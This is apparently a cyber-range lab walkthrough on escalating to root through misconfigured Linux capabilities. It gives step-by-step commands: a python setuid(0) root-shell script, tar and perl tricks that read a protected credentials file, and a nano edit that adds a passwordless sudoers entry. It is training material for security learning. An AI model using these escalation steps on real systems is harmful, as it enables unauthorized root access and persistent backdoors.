## **INTRODUCTION**

This scenario will help you to understand how it is possible to take advantage of Linux capabilities when they are not well configured.

Following the guidelines, you will exploit common misconfigurations of Linux capabilities.

After getting root access, you'll be able to find a flag at /root/pwned.txt and submit it in the assessments section.

### **What is Linux Capabilities?**

Normally root user is the unique user to be able to do certain things as setuid, change file permissions, change file owner, etc.

If a low privilege user has to have the possibility to execute a binary and that this binary has to execute certain privileged actions, instead of giving them full root access,

it's possible to assign the binary the possibility to execute certain actions as root.

Taking advantage of this, it's possible to allow a binary to modify network configuration, read a privileged file, change file permissions, etc. without matter who is executing it.

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a CentOS VM.

Browser-based access is provided via the ssh service for webshell.

|**VM**|**IP**|**Username**|**Password**|
|---|---|---|---|
|LinuxHost01|192.168.125.50|user|password|

For VPN access steps see the Rules section.

## **PRIVILEGE ESCALATION**

These guidelines will show, step by step, how it is possible to take advantage of different misconfigurations of Linux Capabilities.

### 1. CAP_SETUID

a) Use `getcap` command to list the enabled capabilities. In this case, **python** has the _cap_setuid_ capability, this allows this binary to make arbitrary manipulation of process UIDs and consequently can execute commands as root user by setting the UID to 0.

```
getcap -r / 2>/dev/null
```

![](https://cdn.cyberranges.com/public/user/61768ec08e0b2b0007f84487/7d768b8f_KOjHHJyxVs.png)

b) Taking advantage of the capability to act as root, it's possible to create a python script to get a root shell using bash.

```
nano /tmp/get_root.py
```

c) The script imports the os system library, it sets the user as root, and it executes a bash terminal.

```
import os

os.setuid(0)
os.system("/bin/bash")
```

d) Executing the script will result in a root shell.

```
python /tmp/get_root.py
```

![](https://cdn.cyberranges.com/public/user/61768ec08e0b2b0007f84487/561402f9_yjajaez2Ix.png)

### 2. CAP_DAC_READ_SEARCH

a) Use _getcap_ command to list the enabled capabilities. In this case, **tar** has the **_cap_dac_read_search_** capability, this allows the binary to bypass file/directory read/execute permission checks and consequently read the entire filesystem.

```
getcap -r / 2>/dev/null
```

![](https://cdn.cyberranges.com/public/user/61768ec08e0b2b0007f84487/a074c639_rT9tDyUDsA.png)

b) Having access to the entire filesystem it is possible to read a credentials file at the root of the filesystem. The first step to take this is created a tar.gz file including inside it the credentials file.

```
tar -czf credentials.tar.gz /credentials.txt
```

c) After get the tar.gz file is possible to untar it and all the untar files will have as owner the current user.

```
tar -xvf credentials.tar.gz 
```

d) Being the current user the owner of the new file credentials.txt it is possible to modify the permissions to allow read it.

```
chmod 777 credentials.txt
```

e) Once it is possible to read the file, the root password will be exposed.

```
cat credentials.txt
```

f) Having the root password, it is possible to get a root terminal.

```
su root
```

![](https://cdn.cyberranges.com/public/user/61768ec08e0b2b0007f84487/6f10a1d8_XmzMZGmZbI.png)

### 3. CAP_CHOWN

a) Use _getcap_ command to list the enabled capabilities. In this case, **perl** has the **_cap_chown_** capability, this allows this binary to make arbitrary changes to file UIDs and GIDs and consequently modify the owner of a file.

```
getcap -r / 2>/dev/null
```

![](https://cdn.cyberranges.com/public/user/61768ec08e0b2b0007f84487/22ad2a08_R4lFgZ70My.png)

b) Having the perl binary the capability of changing the owner of a file, it's possible to execute the chown command to give the ownership of the /credentials.txt to the current low privilege user.

NOTE: 1001 match with the uid that is given to every user at _/etc/passwd_, in this case current user has the 1001 uid.

```
perl -e "chown 1001, 1001, '/credentials.txt'"
```

c) As the owner at this moment is the current user, it's possible to see the content of the file.

```
cat /credentials.txt
```

d) Having the root password it is possible to get a root terminal.

```
su root
```

![](https://cdn.cyberranges.com/public/user/61768ec08e0b2b0007f84487/00d16678_3wP4sNICqu.png)

### 4. CAP_DAC_OVERRIDE

a) Use _getcap_ command to list the enabled capabilities. In this case, **nano** has the cap_dac_override (dac: discretionary access control) capability this allows this binary to bypass file read, write and execute permission checks and consequently edit every file of the filesystem.

```
getcap -r / 2>/dev/null
```

![](https://cdn.cyberranges.com/public/user/61768ec08e0b2b0007f84487/e505df1c_orx7iv50kx.png)

b) Taking advantage of the capability of nano, it's possible to edit the sudoers file to, using sudo, allow low privilege user execute commands as root.

```
nano /etc/sudoers
```

c) Appending the next line to the end of the file will allow the current user to act as root without any password.

```
user ALL=(ALL) NOPASSWD:ALL
```

![](https://cdn.cyberranges.com/public/user/61768ec08e0b2b0007f84487/4e9f34dd_vmware_2CyU6KskBb.png)

d) It's possible to execute the next command to get a root shell.

```
sudo -i
```

![](https://cdn.cyberranges.com/public/user/61768ec08e0b2b0007f84487/652933eb_y5YcxqCZqa.png)

## **REFERENCES**

- https://man7.org/linux/man-pages/man7/capabilities.7.html
    

- https://linux-audit.com/linux-capabilities-101